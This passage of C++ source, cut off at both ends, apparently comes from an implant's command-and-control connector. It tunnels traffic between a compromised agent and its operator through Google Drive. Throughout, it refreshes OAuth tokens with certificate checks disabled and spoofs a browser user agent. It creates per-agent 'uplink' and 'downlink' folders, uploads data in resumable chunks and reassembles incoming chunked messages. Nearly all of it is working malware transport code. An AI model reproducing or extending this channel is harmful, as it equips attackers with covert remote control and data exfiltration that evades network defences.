		this->chunk_temp_file = INVALID_HANDLE_VALUE;
	}
	if (this->chunk_temp_path[0]) {
		ApiWin->DeleteFileA(this->chunk_temp_path);
		this->chunk_temp_path[0] = 0;
	}
	if (this->chunk_received) func->LocalFree(this->chunk_received);
	if (this->chunk_file_ids) {
		for (ULONG i = 0; i < this->chunk_total; i++) {
			if (this->chunk_file_ids[i]) func->LocalFree(this->chunk_file_ids[i]);
		}
		func->LocalFree(this->chunk_file_ids);
	}
	if (this->chunk_part_sizes) func->LocalFree(this->chunk_part_sizes);
	if (this->chunk_msg_id) func->LocalFree(this->chunk_msg_id);

	this->chunk_msg_id = NULL;
	this->chunk_total = 0;
	this->chunk_count = 0;
	this->chunk_received = NULL;
	this->chunk_part_sizes = NULL;
	this->chunk_file_ids = NULL;
}

BOOL ConnectorGDrive::OpenChunkTempFile(const CHAR* msg_id)
{
	if (!msg_id || !this->agent_id || !this->func || !this->func->SetFilePointerEx)
		return FALSE;

	DWORD msgHash = Djb2A((PUCHAR)msg_id);
	ApiWin->snprintf(
		this->chunk_temp_path,
		sizeof(this->chunk_temp_path),
		"gdrive_recv_%s_%08x.tmp",
		this->agent_id,
		msgHash);

	this->chunk_temp_file = ApiWin->CreateFileA(
		this->chunk_temp_path,
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ,
		NULL,
		CREATE_ALWAYS,
		FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_DELETE_ON_CLOSE,
		NULL);

	if (this->chunk_temp_file == INVALID_HANDLE_VALUE) {
		GDRV_ERROR("OpenChunkTempFile: failed to create %s (LE=%d)",
			this->chunk_temp_path, ApiWin->GetLastError());
		this->chunk_temp_path[0] = 0;
		return FALSE;
	}

	GDRV_DEBUG("OpenChunkTempFile: using %s for msg=%s", this->chunk_temp_path, msg_id);
	return TRUE;
}

BOOL ConnectorGDrive::WriteChunkToTempFile(ULONG chunk_index, const BYTE* data, ULONG size)
{
	if (this->chunk_temp_file == INVALID_HANDLE_VALUE || !data || size == 0 ||
		!this->func || !this->func->SetFilePointerEx)
		return FALSE;

	ULONGLONG encodedStride = (ULONGLONG)this->chunk_size_kib * 1024ULL;
	ULONGLONG rawStride = (encodedStride / 4ULL) * 3ULL;
	ULONGLONG offset = (ULONGLONG)chunk_index * rawStride;
	if (rawStride == 0 || offset > 0x7fffffffffffffffULL) {
		GDRV_ERROR("WriteChunkToTempFile: invalid stride/offset for chunk %u", chunk_index);
		return FALSE;
	}

	LARGE_INTEGER position;
	position.QuadPart = (LONGLONG)offset;
	if (!this->func->SetFilePointerEx(this->chunk_temp_file, position, NULL, FILE_BEGIN)) {
		GDRV_ERROR("WriteChunkToTempFile: seek failed for chunk %u (LE=%d)",
			chunk_index, ApiWin->GetLastError());
		return FALSE;
	}

	ULONG totalWritten = 0;
	while (totalWritten < size) {
		DWORD written = 0;
		DWORD toWrite = size - totalWritten;
		if (toWrite > 64 * 1024)
			toWrite = 64 * 1024;
		if (!ApiWin->WriteFile(
				this->chunk_temp_file,
				data + totalWritten,
				toWrite,
				&written,
				NULL) || written == 0) {
			GDRV_ERROR("WriteChunkToTempFile: write failed for chunk %u at %u/%u (LE=%d)",
				chunk_index, totalWritten, size, ApiWin->GetLastError());
			return FALSE;
		}
		totalWritten += written;
	}

	return TRUE;
}

BOOL ConnectorGDrive::ReadChunkTempFile(BYTE** out_data, ULONG* out_size)
{
	if (!out_data || !out_size) return FALSE;
	*out_data = NULL;
	*out_size = 0;

	if (this->chunk_temp_file == INVALID_HANDLE_VALUE || !this->chunk_received ||
		!this->chunk_part_sizes || !this->func || !this->func->SetFilePointerEx)
		return FALSE;

	ULONGLONG encodedStride = (ULONGLONG)this->chunk_size_kib * 1024ULL;
	ULONGLONG rawStride = (encodedStride / 4ULL) * 3ULL;
	ULONGLONG totalSize = 0;

	for (ULONG i = 0; i < this->chunk_total; i++) {
		if (!this->chunk_received[i] || this->chunk_part_sizes[i] == 0) {
			GDRV_ERROR("ReadChunkTempFile: missing chunk %u/%u", i + 1, this->chunk_total);
			return FALSE;
		}
		if (i + 1 < this->chunk_total && this->chunk_part_sizes[i] != rawStride) {
			GDRV_ERROR("ReadChunkTempFile: non-final chunk %u has invalid decoded size %u (expected %llu)",
				i + 1, this->chunk_part_sizes[i], (unsigned long long)rawStride);
			return FALSE;
		}
		totalSize += this->chunk_part_sizes[i];
	}

	// RecvSize() returns int, so reject messages that cannot be represented.
	if (totalSize == 0 || totalSize > 0x7fffffffULL) {
		GDRV_ERROR("ReadChunkTempFile: assembled message size unsupported (%llu)",
			(unsigned long long)totalSize);
		return FALSE;
	}

	BYTE* data = (BYTE*)func->LocalAlloc(0, (SIZE_T)totalSize);
	if (!data) {
		GDRV_ERROR("ReadChunkTempFile: failed to allocate %llu bytes",
			(unsigned long long)totalSize);
		return FALSE;
	}

	LARGE_INTEGER position;
	position.QuadPart = 0;
	if (!this->func->SetFilePointerEx(this->chunk_temp_file, position, NULL, FILE_BEGIN)) {
		GDRV_ERROR("ReadChunkTempFile: seek to start failed (LE=%d)", ApiWin->GetLastError());
		func->LocalFree(data);
		return FALSE;
	}

	ULONG totalRead = 0;
	while (totalRead < (ULONG)totalSize) {
		DWORD bytesRead = 0;
		DWORD toRead = (ULONG)totalSize - totalRead;
		if (toRead > 64 * 1024)
			toRead = 64 * 1024;
		if (!ApiWin->ReadFile(
				this->chunk_temp_file,
				data + totalRead,
				toRead,
				&bytesRead,
				NULL) || bytesRead == 0) {
			GDRV_ERROR("ReadChunkTempFile: read failed at %u/%llu (LE=%d)",
				totalRead, (unsigned long long)totalSize, ApiWin->GetLastError());
			func->LocalFree(data);
			return FALSE;
		}
		totalRead += bytesRead;
	}

	*out_data = data;
	*out_size = totalRead;
	return TRUE;
}

// ==================== OAuth2 Token Refresh ====================

BOOL ConnectorGDrive::RefreshAccessToken()
{
	GDRV_INFO("RefreshAccessToken: requesting new access token...");
	GDRV_DEBUG("RefreshAccessToken: client_id=%s..., client_secret.len=%d, refresh_token.len=%d",
		this->client_id ? this->client_id : "(null)",
		this->client_secret ? StrLenA(this->client_secret) : 0,
		this->refresh_token ? StrLenA(this->refresh_token) : 0);

	// Build POST body: client_id=...&client_secret=...&refresh_token=...&grant_type=refresh_token
	CHAR body[4096];
	ULONG bodyLen = 0;

	const CHAR* p1 = "client_id=";
	memcpy(body + bodyLen, p1, StrLenA(p1)); bodyLen += StrLenA(p1);
	memcpy(body + bodyLen, this->client_id, StrLenA(this->client_id)); bodyLen += StrLenA(this->client_id);

	body[bodyLen++] = '&';
	const CHAR* p2 = "client_secret=";
	memcpy(body + bodyLen, p2, StrLenA(p2)); bodyLen += StrLenA(p2);
	memcpy(body + bodyLen, this->client_secret, StrLenA(this->client_secret)); bodyLen += StrLenA(this->client_secret);

	body[bodyLen++] = '&';
	const CHAR* p3 = "refresh_token=";
	memcpy(body + bodyLen, p3, StrLenA(p3)); bodyLen += StrLenA(p3);
	memcpy(body + bodyLen, this->refresh_token, StrLenA(this->refresh_token)); bodyLen += StrLenA(this->refresh_token);

	body[bodyLen++] = '&';
	const CHAR* p4 = "grant_type=refresh_token";
	memcpy(body + bodyLen, p4, StrLenA(p4)); bodyLen += StrLenA(p4);
	body[bodyLen] = 0;

	GDRV_DEBUG("RefreshAccessToken: POST body=%d bytes to oauth2.googleapis.com/token", bodyLen);

	// Open internet
	HINTERNET hInternet = func->InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
	if (!hInternet) {
		GDRV_ERROR("RefreshAccessToken: InternetOpenA failed (LE=%d)", func->GetLastError());
		return FALSE;
	}

	HINTERNET hConnect = func->InternetConnectA(hInternet, "oauth2.googleapis.com", 443, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
	if (!hConnect) {
		GDRV_ERROR("RefreshAccessToken: InternetConnectA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	CHAR acceptTypes[] = {'*', '/', '*', 0};
	LPCSTR rgpszAcceptTypes[] = {acceptTypes, 0};
	DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_SECURE;

	HINTERNET hRequest = func->HttpOpenRequestA(hConnect, "POST", "/token", NULL, NULL, rgpszAcceptTypes, flags, 0);
	if (!hRequest) {
		GDRV_ERROR("RefreshAccessToken: HttpOpenRequestA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	CHAR headers[] = "Content-Type: application/x-www-form-urlencoded\r\n";

	DWORD dwFlags = 0;
	DWORD dwBuffer = sizeof(DWORD);
	func->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer);
	dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
	func->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));

	BOOL sent = func->HttpSendRequestA(hRequest, headers, StrLenA(headers), body, bodyLen);
	if (!sent) {
		GDRV_ERROR("RefreshAccessToken: HttpSendRequestA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hRequest);
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	DWORD statusCode = 0;
	DWORD statusCodeSize = sizeof(statusCode);
	if (func->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &statusCode, &statusCodeSize, NULL)) {
		GDRV_DEBUG("RefreshAccessToken: HTTP status code=%d", statusCode);
	}

	// Read response
	ULONG totalRead = 0;
	BYTE* buffer = NULL;

	while (TRUE) {
		DWORD bytesRead = 0;
		CHAR tempBuf[4096];

		if (!func->InternetReadFile(hRequest, tempBuf, sizeof(tempBuf), &bytesRead)) {
			break;
		}
		if (bytesRead == 0) break;

		BYTE* newBuf = (BYTE*)func->LocalAlloc(0, totalRead + bytesRead);
		if (!newBuf) break;
		if (buffer && totalRead > 0) {
			memcpy(newBuf, buffer, totalRead);
			func->LocalFree(buffer);
		}
		buffer = newBuf;
		memcpy(buffer + totalRead, tempBuf, bytesRead);
		totalRead += bytesRead;
	}

	func->InternetCloseHandle(hRequest);
	func->InternetCloseHandle(hConnect);
	func->InternetCloseHandle(hInternet);

	if (totalRead == 0 || !buffer) {
		GDRV_ERROR("RefreshAccessToken: received empty response (status=%d)", statusCode);
		return FALSE;
	}

	// Null-terminate
	{
		BYTE* nullBuf = (BYTE*)func->LocalAlloc(0, totalRead + 1);
		if (nullBuf) {
			memcpy(nullBuf, buffer, totalRead);
			nullBuf[totalRead] = 0;
			func->LocalFree(buffer);
			buffer = nullBuf;
		}
	}

	GDRV_DEBUG("RefreshAccessToken: response=[%s]", (CHAR*)buffer);

	CHAR* token = TransportJsonExtractString((CHAR*)buffer, "access_token", func->LocalAlloc);
	if (!token) {
		CHAR* errorDesc = TransportJsonExtractString((CHAR*)buffer, "error", func->LocalAlloc);
		if (errorDesc) {
			GDRV_ERROR("RefreshAccessToken: OAuth error='%s'", errorDesc);
			func->LocalFree(errorDesc);
		}
		CHAR* errorDesc2 = TransportJsonExtractString((CHAR*)buffer, "error_description", func->LocalAlloc);
		if (errorDesc2) {
			GDRV_ERROR("RefreshAccessToken: OAuth error_description='%s'", errorDesc2);
			func->LocalFree(errorDesc2);
		}
		func->LocalFree(buffer);
		GDRV_ERROR("RefreshAccessToken: failed to extract access_token from response");
		return FALSE;
	}

	ULONG expiresIn = 3600;
	CHAR* expiresKey = StrStrA((CHAR*)buffer, "\"expires_in\"");
	if (expiresKey) {
		CHAR* colon = StrChrA(expiresKey, ':');
		ULONGLONG parsedExpires = colon ? ParseDecimalU64(colon + 1) : 0;
		if (parsedExpires > 0 && parsedExpires <= 0x7fffffffULL)
			expiresIn = (ULONG)parsedExpires;
	}

	// Refresh one minute early. For unusually short-lived tokens, refresh at
	// half-life so the scheduled interval always remains positive.
	ULONG refreshLead = expiresIn > 120 ? 60 : (expiresIn / 2);
	ULONG refreshAfter = expiresIn > refreshLead ? expiresIn - refreshLead : 1;
	ULONGLONG refreshAfterMs64 = (ULONGLONG)refreshAfter * 1000ULL;
	if (refreshAfterMs64 > 0x7fffffffULL)
		refreshAfterMs64 = 0x7fffffffULL;

	GDRV_INFO("RefreshAccessToken: token obtained (len=%d, expires_in=%us, refresh_in=%us)",
		StrLenA(token), expiresIn, refreshAfter);

	if (this->access_token)
		func->LocalFree(this->access_token);
	this->access_token = token;
	this->token_refresh_at_tick = ApiWin->GetTickCount() + (DWORD)refreshAfterMs64;
	func->LocalFree(buffer);

	return TRUE;
}

BOOL ConnectorGDrive::EnsureAccessTokenFresh()
{
	if (!this->access_token || this->token_refresh_at_tick == 0)
		return RefreshAccessToken();

	DWORD now = ApiWin->GetTickCount();
	if ((LONG)(now - this->token_refresh_at_tick) < 0)
		return TRUE;

	GDRV_INFO("EnsureAccessTokenFresh: access token reached proactive refresh point");
	return RefreshAccessToken();
}

void ConnectorGDrive::UpdateTransportHealth(BOOL success, const CHAR* phase)
{
	if (success) {
		if (this->consecutive_failures > 0) {
			GDRV_INFO("Transport recovered after %u consecutive failures", this->consecutive_failures);
		}
		this->consecutive_failures = 0;
		return;
	}

	this->consecutive_failures++;
	GDRV_WARN("Transport failure phase=%s count=%u/%u",
		phase ? phase : "unknown",
		this->consecutive_failures,
		(ULONG)GDRIVE_MAX_CONSECUTIVE_FAILURES);

	if (this->consecutive_failures >= GDRIVE_MAX_CONSECUTIVE_FAILURES) {
		GDRV_ERROR("Transport failure threshold reached; marking connector disconnected");
		this->connected = FALSE;
	}
}

// ==================== Google Drive API Operations ====================

// Build authorization header
static void BuildAuthHeader(CHAR* buf, ULONG bufSize, const CHAR* accessToken) {
	ULONG offset = 0;
	const CHAR* prefix = "Authorization: Bearer ";
	ULONG preLen = StrLenA(prefix);
	memcpy(buf, prefix, preLen);
	offset += preLen;
	memcpy(buf + offset, accessToken, StrLenA(accessToken));
	offset += StrLenA(accessToken);
	buf[offset++] = '\r';
	buf[offset++] = '\n';
	buf[offset] = 0;
}

BOOL ConnectorGDrive::FindFolder(const CHAR* parent_folder_id, const CHAR* name, CHAR** out_folder_id)
{
	if (!out_folder_id) return FALSE;
	*out_folder_id = NULL;
	if (!parent_folder_id || !name || !this->access_token)
		return FALSE;

	CHAR query[1024];
	ApiWin->snprintf(query, sizeof(query),
		"'%s' in parents and trashed=false and mimeType='application/vnd.google-apps.folder' and name='%s'",
		parent_folder_id, name);

	CHAR encodedQuery[3072];
	UrlEncode(query, encodedQuery, sizeof(encodedQuery));

	CHAR url[4096];
	ApiWin->snprintf(url, sizeof(url),
		"https://www.googleapis.com/drive/v3/files?spaces=drive&pageSize=1&fields=files(id,name,mimeType)&q=%s",
		encodedQuery);

	CHAR headers[2048];
	BuildAuthHeader(headers, sizeof(headers), this->access_token);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	DWORD statusCode = 0;
	if (!HttpRequest(func, "GET", url, headers, NULL, 0, &response, &responseSize, &statusCode)) {
		GDRV_ERROR("FindFolder: query failed parent=%s name=%s status=%d",
			parent_folder_id, name, statusCode);
		return FALSE;
	}

	CHAR* folderId = TransportJsonExtractString((CHAR*)response, "id", func->LocalAlloc);
	func->LocalFree(response);
	if (!folderId) {
		GDRV_DEBUG("FindFolder: folder not found parent=%s name=%s", parent_folder_id, name);
		return FALSE;
	}

	*out_folder_id = folderId;
	GDRV_DEBUG("FindFolder: found parent=%s name=%s id=%s", parent_folder_id, name, folderId);
	return TRUE;
}

BOOL ConnectorGDrive::CreateFolder(const CHAR* parent_folder_id, const CHAR* name, CHAR** out_folder_id)
{
	if (!out_folder_id) return FALSE;
	*out_folder_id = NULL;
	if (!parent_folder_id || !name || !this->access_token)
		return FALSE;

	CHAR body[2048];
	ULONG bodyLen = 0;
	const CHAR* prefix = "{\"name\":\"";
	memcpy(body + bodyLen, prefix, StrLenA(prefix));
	bodyLen += StrLenA(prefix);
	if (!TransportJsonAppendEscaped(body, sizeof(body), &bodyLen, name))
		return FALSE;
	const CHAR* suffix = "\",\"mimeType\":\"application/vnd.google-apps.folder\",\"parents\":[\"";
	memcpy(body + bodyLen, suffix, StrLenA(suffix));
	bodyLen += StrLenA(suffix);
	memcpy(body + bodyLen, parent_folder_id, StrLenA(parent_folder_id));
	bodyLen += StrLenA(parent_folder_id);
	body[bodyLen++] = '"';
	body[bodyLen++] = ']';
	body[bodyLen++] = '}';
	body[bodyLen] = 0;

	CHAR headers[2048];
	BuildAuthHeader(headers, sizeof(headers), this->access_token);
	ULONG headerLen = StrLenA(headers);
	const CHAR* contentType = "Content-Type: application/json; charset=UTF-8\r\n";
	memcpy(headers + headerLen, contentType, StrLenA(contentType) + 1);

	const CHAR* url = "https://www.googleapis.com/drive/v3/files?fields=id,name,mimeType";
	BYTE* response = NULL;
	ULONG responseSize = 0;
	DWORD statusCode = 0;
	if (!HttpRequest(func, "POST", url, headers, body, bodyLen, &response, &responseSize, &statusCode)) {
		GDRV_ERROR("CreateFolder: failed parent=%s name=%s status=%d",
			parent_folder_id, name, statusCode);
		return FALSE;
	}

	CHAR* folderId = TransportJsonExtractString((CHAR*)response, "id", func->LocalAlloc);
	func->LocalFree(response);
	if (!folderId) {
		GDRV_ERROR("CreateFolder: response did not contain folder id for name=%s", name);
		return FALSE;
	}

	*out_folder_id = folderId;
	GDRV_INFO("CreateFolder: created parent=%s name=%s id=%s",
		parent_folder_id, name, folderId);
	return TRUE;
}

BOOL ConnectorGDrive::EnsureAgentFolders()
{
	if (!this->folder_id || !this->agent_id)
		return FALSE;

	if (this->agent_folder_id) {
		func->LocalFree(this->agent_folder_id);
		this->agent_folder_id = NULL;
	}
	if (this->uplink_folder_id) {
		func->LocalFree(this->uplink_folder_id);
		this->uplink_folder_id = NULL;
	}
	if (this->downlink_folder_id) {
		func->LocalFree(this->downlink_folder_id);
		this->downlink_folder_id = NULL;
	}

	if (!FindFolder(this->folder_id, this->agent_id, &this->agent_folder_id) &&
		!CreateFolder(this->folder_id, this->agent_id, &this->agent_folder_id)) {
		GDRV_ERROR("EnsureAgentFolders: failed to find or create agent folder %s", this->agent_id);
		return FALSE;
	}

	if (!FindFolder(this->agent_folder_id, "uplink", &this->uplink_folder_id) &&
		!CreateFolder(this->agent_folder_id, "uplink", &this->uplink_folder_id)) {
		GDRV_ERROR("EnsureAgentFolders: failed to find or create uplink folder");
		return FALSE;
	}

	GDRV_INFO("EnsureAgentFolders: agent=%s folder=%s uplink=%s",
		this->agent_id, this->agent_folder_id, this->uplink_folder_id);
	return TRUE;
}

// Create a file with Google Drive resumable upload (metadata first, content by chunks)
BOOL ConnectorGDrive::CreateFile(const CHAR* parent_folder_id, const CHAR* name, const BYTE* content, ULONG contentSize, const CHAR* appPropsJson, CHAR** out_file_id)
{
	GDRV_DEBUG("CreateFile: parent=%s, resumable name=%s, content=%d bytes, props=%s",
		parent_folder_id ? parent_folder_id : "(null)", name, contentSize,
		appPropsJson ? appPropsJson : "(null)");

	if (!out_file_id) {
		GDRV_ERROR("CreateFile: out_file_id is null");
		return FALSE;
	}
	*out_file_id = NULL;

	if (!parent_folder_id || StrLenA(parent_folder_id) == 0) {
		GDRV_ERROR("CreateFile: parent_folder_id not available");
		return FALSE;
	}
	if (!this->access_token) {
		GDRV_ERROR("CreateFile: access_token not available");
		return FALSE;
	}

	ULONG chunkSize = this->chunk_size_kib ? (this->chunk_size_kib * 1024) : GDRIVE_CHUNK_RAW_SIZE;
	if (chunkSize == 0) chunkSize = GDRIVE_CHUNK_RAW_SIZE;
	// Google Drive recommends chunk sizes that are multiples of 256 KiB.
	if (chunkSize < 262144) chunkSize = 262144;
	chunkSize = (chunkSize / 262144) * 262144;

	CHAR uploadError[256];
	uploadError[0] = 0;

	CHAR* uploadUri = NULL;
	if (!CreateGDriveUploadSession(parent_folder_id, contentSize, name, appPropsJson, &uploadUri, uploadError, sizeof(uploadError))) {
		GDRV_ERROR("CreateFile: failed to create resumable session: %s", uploadError);
		return FALSE;
	}

	ULONGLONG offset = 0;
	BOOL completed = FALSE;
	BOOL uploadEmpty = (contentSize == 0);
	CHAR* fileId = NULL;

	while (offset < contentSize || uploadEmpty) {
		ULONG sendSize = 0;
		const BYTE* sendData = NULL;
		if (!uploadEmpty) {
			ULONGLONG remaining64 = (ULONGLONG)contentSize - offset;
			sendSize = (remaining64 > chunkSize) ? chunkSize : (ULONG)remaining64;
			sendData = content + (ULONG)offset;
		}

		BOOL accepted = FALSE;
		BOOL retryable = FALSE;
		ULONGLONG nextOffset = 0;
		for (ULONG attempt = 0; attempt <= 3; attempt++) {
			retryable = FALSE;
			accepted = UploadGDriveChunk(uploadUri, sendData, sendSize, offset, contentSize,
				&fileId, &nextOffset, &completed, &retryable, uploadError, sizeof(uploadError));
			if (accepted)
				break;
			if (!retryable || attempt == 3)
				break;
			::Sleep(1000);
		}

		if (!accepted) {
			GDRV_ERROR("CreateFile: chunk upload failed at offset=%llu: %s", (unsigned long long)offset, uploadError);
			if (fileId) func->LocalFree(fileId);
			if (uploadUri) func->LocalFree(uploadUri);
			return FALSE;
		}

		if (completed)
			break;

		if (uploadEmpty) {
			GDRV_ERROR("CreateFile: empty upload accepted but not completed");
			if (fileId) func->LocalFree(fileId);
			if (uploadUri) func->LocalFree(uploadUri);
			return FALSE;
		}

		if (nextOffset == 0)
			nextOffset = offset + sendSize;
		if (nextOffset <= offset) {
			GDRV_ERROR("CreateFile: chunk upload did not advance (offset=%llu next=%llu)",
				(unsigned long long)offset, (unsigned long long)nextOffset);
			if (fileId) func->LocalFree(fileId);
			if (uploadUri) func->LocalFree(uploadUri);
			return FALSE;
		}
		if (nextOffset > contentSize)
			nextOffset = contentSize;
		offset = nextOffset;
	}

	if (!fileId) {
		GDRV_ERROR("CreateFile: upload completed but file ID was not returned");
		if (uploadUri) func->LocalFree(uploadUri);
		return FALSE;
	}

	GDRV_INFO("CreateFile: resumable created file id=%s, name=%s", fileId, name);
	if (uploadUri) func->LocalFree(uploadUri);
	*out_file_id = fileId;
	return TRUE;
}

BOOL ConnectorGDrive::CreateGDriveUploadSession(const CHAR* parent_folder_id, ULONGLONG contentSize, const CHAR* name, const CHAR* appPropsJson, CHAR** out_upload_uri, CHAR* error, ULONG errorSize)
{
	if (!out_upload_uri) return FALSE;
	*out_upload_uri = NULL;

	// Build JSON metadata body for the resumable session creation request.
	CHAR metadata[4096];
	ULONG mdLen = 0;
	const CHAR* md1 = "{\"name\":\"";
	memcpy(metadata + mdLen, md1, StrLenA(md1)); mdLen += StrLenA(md1);
	if (!TransportJsonAppendEscaped(metadata, sizeof(metadata), &mdLen, name)) {
		SetUploadError(error, errorSize, "file name too large");
		GDRV_ERROR("CreateFile: name too large");
		return FALSE;
	}
	metadata[mdLen++] = '"';
	metadata[mdLen++] = ',';

	const CHAR* md2 = "\"parents\":[\"";
	memcpy(metadata + mdLen, md2, StrLenA(md2)); mdLen += StrLenA(md2);
	memcpy(metadata + mdLen, parent_folder_id, StrLenA(parent_folder_id)); mdLen += StrLenA(parent_folder_id);
	metadata[mdLen++] = '"';
	metadata[mdLen++] = ']';
	metadata[mdLen++] = ',';

	const CHAR* md3 = "\"mimeType\":\"application/octet-stream\"";
	memcpy(metadata + mdLen, md3, StrLenA(md3)); mdLen += StrLenA(md3);

	if (appPropsJson && StrLenA(appPropsJson) > 0) {
		metadata[mdLen++] = ',';
		const CHAR* md4 = "\"appProperties\":";
		memcpy(metadata + mdLen, md4, StrLenA(md4)); mdLen += StrLenA(md4);
		memcpy(metadata + mdLen, appPropsJson, StrLenA(appPropsJson)); mdLen += StrLenA(appPropsJson);
	}

	metadata[mdLen++] = '}';
	metadata[mdLen] = 0;

	const CHAR* sessionUrl = "https://www.googleapis.com/upload/drive/v3/files?uploadType=resumable&fields=id,name,createdTime,modifiedTime,appProperties";

	CHAR headers[4096];
	ULONG hdrLen = 0;
	const CHAR* authPrefix = "Authorization: Bearer ";
	memcpy(headers + hdrLen, authPrefix, StrLenA(authPrefix)); hdrLen += StrLenA(authPrefix);
	memcpy(headers + hdrLen, this->access_token, StrLenA(this->access_token)); hdrLen += StrLenA(this->access_token);
	headers[hdrLen++] = '\r'; headers[hdrLen++] = '\n';

	const CHAR* jsonType = "Content-Type: application/json; charset=UTF-8\r\n";
	memcpy(headers + hdrLen, jsonType, StrLenA(jsonType)); hdrLen += StrLenA(jsonType);
	const CHAR* uploadType = "X-Upload-Content-Type: application/octet-stream\r\n";
	memcpy(headers + hdrLen, uploadType, StrLenA(uploadType)); hdrLen += StrLenA(uploadType);
	ApiWin->snprintf(headers + hdrLen, sizeof(headers) - hdrLen, "X-Upload-Content-Length: %llu\r\n", (unsigned long long)contentSize);
	hdrLen += StrLenA(headers + hdrLen);
	headers[hdrLen] = 0;

	CHAR* uploadUri = NULL;
	BYTE* response = NULL;
	ULONG responseSize = 0;
	DWORD statusCode = 0;

	BOOL sessionOk = HttpRequestCaptureHeader(
		func, "POST", sessionUrl, headers, metadata, mdLen,
		"Location", &uploadUri, &response, &responseSize, &statusCode, FALSE);
	if (response) func->LocalFree(response);

	if (!sessionOk || !uploadUri) {
		GDRV_ERROR("CreateFile: failed to create resumable session (status=%d)", statusCode);
		if (uploadUri) func->LocalFree(uploadUri);
		SetUploadError(error, errorSize, "failed to create resumable session");
		return FALSE;
	}

	*out_upload_uri = uploadUri;
	GDRV_DEBUG("CreateFile: resumable session uri acquired");
	return TRUE;
}

BOOL ConnectorGDrive::UploadGDriveChunk(const CHAR* uploadUri, const BYTE* data, ULONG dataSize, ULONGLONG offset, ULONGLONG totalSize,
	CHAR** out_file_id, ULONGLONG* out_next_offset, BOOL* out_completed, BOOL* out_retryable, CHAR* error, ULONG errorSize)
{
	const CHAR* authPrefix = "Authorization: Bearer ";
	const CHAR* octetType = "Content-Type: application/octet-stream\r\n";
	ULONGLONG endOffset = dataSize ? (offset + dataSize - 1) : 0;

	if (out_next_offset) *out_next_offset = 0;
	if (out_completed) *out_completed = FALSE;
	if (out_retryable) *out_retryable = FALSE;

	CHAR chunkHeaders[2048];
	ULONG chLen = 0;
	memcpy(chunkHeaders + chLen, authPrefix, StrLenA(authPrefix)); chLen += StrLenA(authPrefix);
	memcpy(chunkHeaders + chLen, this->access_token, StrLenA(this->access_token)); chLen += StrLenA(this->access_token);
	chunkHeaders[chLen++] = '\r'; chunkHeaders[chLen++] = '\n';
	memcpy(chunkHeaders + chLen, octetType, StrLenA(octetType)); chLen += StrLenA(octetType);
	if (totalSize == 0)
		ApiWin->snprintf(chunkHeaders + chLen, sizeof(chunkHeaders) - chLen, "Content-Length: 0\r\nContent-Range: bytes */0\r\n");
	else
		ApiWin->snprintf(chunkHeaders + chLen, sizeof(chunkHeaders) - chLen, "Content-Length: %lu\r\nContent-Range: bytes %llu-%llu/%llu\r\n", dataSize, (unsigned long long)offset, (unsigned long long)endOffset, (unsigned long long)totalSize);
	chLen += StrLenA(chunkHeaders + chLen);
	chunkHeaders[chLen] = 0;

	CHAR* rangeHeader = NULL;
	BYTE* chunkResp = NULL;
	ULONG chunkRespSize = 0;
	DWORD chunkStatus = 0;

	BOOL ok = HttpRequestCaptureHeader(
		func, "PUT", uploadUri, chunkHeaders,
		(CHAR*)data, dataSize,
		"Range", &rangeHeader, &chunkResp, &chunkRespSize, &chunkStatus, TRUE);

	if (chunkStatus == 401) {
		GDRV_WARN("CreateFile: chunk upload got 401, refreshing token");
		if (RefreshAccessToken()) {
			if (out_retryable) *out_retryable = TRUE;
		}
		else {
			SetUploadError(error, errorSize, "failed to refresh access token");
		}
	}
	else if (ok && chunkStatus == 308) {
		ULONGLONG next = ParseRangeNextOffset(rangeHeader);
		if (next == 0) next = offset + dataSize;
		GDRV_DEBUG("CreateFile: chunk accepted, next offset=%llu", (unsigned long long)next);
		if (out_completed) *out_completed = FALSE;
		if (out_next_offset) *out_next_offset = next;
	}
	else if (ok && (chunkStatus == 200 || chunkStatus == 201)) {
		if (chunkResp && chunkRespSize > 0) {
			BYTE* nullResp = (BYTE*)func->LocalAlloc(0, chunkRespSize + 1);
			if (nullResp) {
				memcpy(nullResp, chunkResp, chunkRespSize);
				nullResp[chunkRespSize] = 0;
				CHAR* fileId = TransportJsonExtractString((CHAR*)nullResp, "id", func->LocalAlloc);
				if (fileId) {
					if (*out_file_id) func->LocalFree(*out_file_id);
					*out_file_id = fileId;
				}
				func->LocalFree(nullResp);
			}
		}
		if (out_completed) *out_completed = TRUE;
		if (out_next_offset) *out_next_offset = totalSize;
	}
	else if (chunkStatus == 429 || chunkStatus >= 500 || chunkStatus == 0) {
		GDRV_WARN("CreateFile: transient chunk failure status=%d", chunkStatus);
		if (out_retryable) *out_retryable = TRUE;
	}
	else {
		GDRV_ERROR("CreateFile: non-retryable chunk failure status=%d", chunkStatus);
		SetUploadError(error, errorSize, "non-retryable chunk failure");
	}

	if (rangeHeader) func->LocalFree(rangeHeader);
	if (chunkResp) func->LocalFree(chunkResp);
	return (ok && (chunkStatus == 308 || chunkStatus == 200 || chunkStatus == 201));
}

// List protocol messages in one direction folder.
BOOL ConnectorGDrive::ListFiles(const CHAR* parent_folder_id, CHAR** out_response, ULONG* out_responseSize)
{
	GDRV_DEBUG("ListFiles: folder=%s", parent_folder_id ? parent_folder_id : "(null)");

	if (!parent_folder_id) {
		GDRV_ERROR("ListFiles: parent_folder_id not available");
		return FALSE;
	}

	// Build URL with q filter and percent-encoding
	// q = '<folder_id>' in parents and trashed = false and appProperties has { key='adaptix_proto' and value='gdrive' }
